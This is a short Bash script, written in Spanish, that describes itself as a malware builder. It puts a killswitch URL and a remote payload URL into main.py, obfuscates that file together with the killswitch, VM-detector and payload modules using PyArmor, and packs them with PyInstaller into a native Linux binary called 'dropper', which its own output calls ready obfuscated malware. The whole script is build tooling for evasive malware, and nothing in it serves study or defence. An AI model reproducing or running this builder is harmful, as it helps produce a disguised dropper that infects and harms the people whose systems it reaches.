#!/bin/bash

export PATH="$HOME/.local/bin:$PATH"

if [ "$#" -ne 2 ]; then
    echo "Uso: ./builder <URL_KILLSWITCH> <URL_PAYLOAD>"
    exit 1
fi

URL_KILL="$1"
URL_PAYLOAD="$2"

echo "[*] Iniciando proceso de Inyección, Ofuscación y Empaquetado..."

mkdir -p builder_tmp
cp *.py builder_tmp/
cd builder_tmp

echo "[*] Inyectando configuración..."
sed -i "s|URL_KILLSWITCH_PLACEHOLDER|$URL_KILL|g" main.py
sed -i "s|URL_PAYLOAD_PLACEHOLDER|$URL_PAYLOAD|g" main.py

echo "[*] Aplicando ofuscación agresiva con PyArmor..."

pyarmor gen -O ofuscado main.py killswitch.py vm_detector.py payload.py

echo "[*] Generando binario nativo de Linux..."
cd ofuscado
pyinstaller --onefile --clean --name dropper main.py

cp dist/dropper ../../dropper
cd ../../
rm -rf builder_tmp

echo "------------------------------------------------------"
echo "[+] ¡Construcción finalizada con éxito!"
echo "[+] Malware nativo ofuscado listo en: ./dropper"
echo "------------------------------------------------------"